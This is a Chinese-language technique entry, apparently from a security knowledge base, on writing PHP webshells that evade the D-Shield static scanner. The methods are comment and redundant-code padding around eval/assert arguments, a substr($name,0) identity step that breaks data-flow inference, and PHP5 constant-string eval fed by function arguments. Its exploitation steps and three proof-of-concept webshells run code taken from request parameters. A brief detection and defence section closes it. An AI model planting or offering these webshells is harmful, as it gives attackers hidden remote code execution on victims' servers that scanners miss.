---
id: web-php-rce-webshell-eval-assert-argument-padding-substr-evasion
title: PHP Webshell 免杀：eval/assert 参数用注释与冗余代码填充、substr 截断中断拼接推断、常量串加函数传参（PHP5）绕过 D盾
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-eval-assert-argument-construction-dshield-evasion
aliases:
- eval 注释拼接免杀
- assert 注释填充
- substr name 0 中断推断
- eval 常量字符串传参
- D盾 Eval 后门绕过
- 冗余代码拼接 eval
tags:
- php
- webshell
- av-bypass
- obfuscation
- eval
- assert
- dshield
- static-scan
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V847
  verified_at: '2026-11-16T06:38:28+08:00'
  notes: 已对照原文与 20 张 D盾 2.1.6.2 截图逐项核对（注释/冗余代码填充、substr(name,0) 中断推断、PHP5 常量串 eval('($p);') 函数传参、assert 需额外壳，PHP5.5.9/7.3.4 实测与截图一致）。未验证点：免杀结论依赖 D盾 2.1.6.2 规则库，未在本地复测。
---

## 一句话结论

D盾 2.1.6.2 会对 eval/assert 的参数做常量拼接推断，但在参数里塞入注释或任意合法代码前后缀、或在赋值与 sink 之间插入一次 `substr($name,0)` 身份变换，就能让推断失效而 0 检出；PHP5 还可把 eval 参数写成常量字符串 `'$a($p);'`，让变量由函数实参在运行时填充，源码中 eval 只面对常量。

## 原理

- **检测模型**：D盾 会把 `eval`/`assert` 参数中的常量拼接起来推断最终代码。裸写 `eval("echo 123;".$name."echo 456;")`（`$name=$_GET[1]`）会被标为「Eval后门 参数:echo 123;$...」；说明它确实会做前缀拼接并尝试识别。
- **注释填充**：`eval("/*cesjoe*/" . $name . " ");` 与单行注释 `eval("//\r\n" . $name . " ");` 均 0 检出——注释是合法 PHP 代码的一部分，拼接后整体仍可执行，但扫描器推断出的“代码”被大段注释干扰。注释内容需要足够多，末尾还要再拼一点字符，否则仍可能命中。
- **assert 更严格**：`assert("/*cesjoe*/" . $name)` 直接写会被识别，需要再包一层函数并加 `if ($name != null) { $name = $name; ... }`（一次无意义自赋值）才能过；assert 的字符串形式在 PHP 7.2+ 已废弃、PHP 8 起不再求值字符串，属过渡期手法。
- **任意代码填充**：不写注释、随便拼合法代码也能过，如 `assert($name."echo 123;")`、`eval("echo 123;" . $name . "echo 456;")`；关键是要有函数壳。
- **substr 身份变换中断推断**：把最外层函数去掉、还原真正“一句话”时，`$name=$_GET[1]; eval("echo 123;".$name."echo 456;");` 会被检出；在中间加一行 `$name=substr($name,0);` 后即 0 检出。`substr($name,0)` 语义上是恒等变换，但静态分析无法把它当作“同一个输入”，从 `$_GET` 到 eval 参数的数据流被切断，D盾 无法再拼出 `_GET` 内容。
- **PHP5 常量串 + 函数传参**：`function abd($a,$p){ eval('$a($p);'); }` 中 eval 的参数是常量单引号字符串，`$a`/`$p` 由函数实参在运行时提供；扫描器只看到 `eval('$a($p);')` 这样的常量，无法追到 `$_GET`。原文实测 PHP 5.5.9 下可执行、D盾 0 检出；同样的 `assert('$a')` 则不行。
- **为什么成立**：静态扫描必须在有限时间内做字符串/数据流推断；注释与冗余拼接让“最终可执行代码”不可判定，`substr($name,0)` 与函数形参引入分析器无法穿透的变换点，而 PHP 运行时照常拼接与求值。

## 触发条件

- PHP 5.x：`eval('$a($p);')` 常量串 + 函数传参可用；PHP 7.x：assert 字符串模式可用（`zend.assertions=1`），注释/拼接类 eval 手法同样适用。
- webshell 文件可落地并被 PHP 解析；请求参数可控。
- 目标是静态文件查杀（D盾 2.1.6.2 2022-01-05 规则）；对 RASP、运行时 hook 无效。
- assert 字符串求值在 PHP 8 已移除，高版本需换 eval 或 system 系 sink。

## 利用步骤

1. 基线：`$name=$_GET[1]; eval("echo 123;".$name."echo 456;");` 确认可执行，同时观察 D盾 报「Eval后门」。
2. 注释填充：`function demo($name){ eval("/*cesjoe*/" . $name." " ); } demo($_GET[1]);`，注释写长一些并在末尾补空格/字符；单行注释用 `//\r\n`。
3. assert 版本：`function demo($name){ if ($name != null) { $name = $name; assert("/*cesjoe*/" . $name); } }`；注意 assert 需要额外壳与无意义赋值才不报。
4. 冗余代码填充：`eval("echo 123;" . $name."echo 456;")` 或 `assert($name."echo 123;")`。
5. 去掉函数壳时加截断：`$name=$_GET[1]; $name=substr($name,0); eval("echo 123;".$name."echo 456;");`。
6. PHP5 常量串：`$a=$_GET[1]; $p=$_GET[2]; function abd($a,$p){ eval('$a($p);'); } abd($a,$p);`，请求 `?1=assert&2=phpinfo();`。
7. 用目标扫描器与 phpinfo payload 分别验证“无检出”和“可执行”。

## PoC

```php
<?php
// 注释填充 eval（PHP 7.3.4 实测，D盾 2.1.6.2 无检出）
function demo($name)
{
    eval("/*cesjoe*/" . $name." " );
}
demo($_GET[1]);
// payload: ?1=phpinfo();
```

```php
<?php
// substr 恒等变换中断数据流推断
$name = $_GET[1];
$name = substr($name, 0);
eval("echo 123;" . $name."echo 456; " );
// payload: ?1=phpinfo();
```

```php
<?php
// PHP5：eval 参数为常量字符串，函数实参在运行时填充
$a = $_GET[1];
$p = $_GET[2];
abd($a, $p);
function abd($a, $p){
    eval('$a($p);');
}
// payload: ?1=assert&2=phpinfo();
```

## 变体与关联

- 注释载体变体：用 ReflectionClass::getDocComment 读取类注释切片后 eval（见 [[web-php-rce-webshell-doccomment-string-carrier]]，注释从“填充干扰”变成“载荷存储”）。
- 拼接内容变体：任意合法代码（echo、赋值、空语句）填充均可，只要拼接后仍是合法 PHP。
- 关联：[[web-php-rce-webshell-nested-block-magical-method-dshield-evasion]]（结构层多层嵌套配套手法）、[[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]（函数名重建与数据流打散）、[[web-php-rce-eval-var-dump-superglobal-variable-function]]（变量函数 + eval 注入的另一种参数形态）。
- 边界：所有结论基于 D盾 2.1.6.2 规则库与 PHP 5.5.9/7.3.4 测试环境；PHP 8 下 assert 字符串与部分写法失效。

## 检测与防御

- 静态检测：对 eval/assert 参数做去注释、去冗余语句后再分析；跟踪 `substr($x,0)`、`strval` 等恒等/半恒等变换，不能把它们当作数据流终点；检测常量化 eval 是否通过函数形参接收入口输入。
- 动态检测：RASP/PHP-FPM hook eval/assert 及变量函数调用，记录实际执行的代码。
- 防御：上传目录禁解析、禁用 eval 与 assert 字符串模式（PHP 8 默认）、部署 RASP 与文件完整性监控；对 webshell 流量与落地文件建立基线比对。
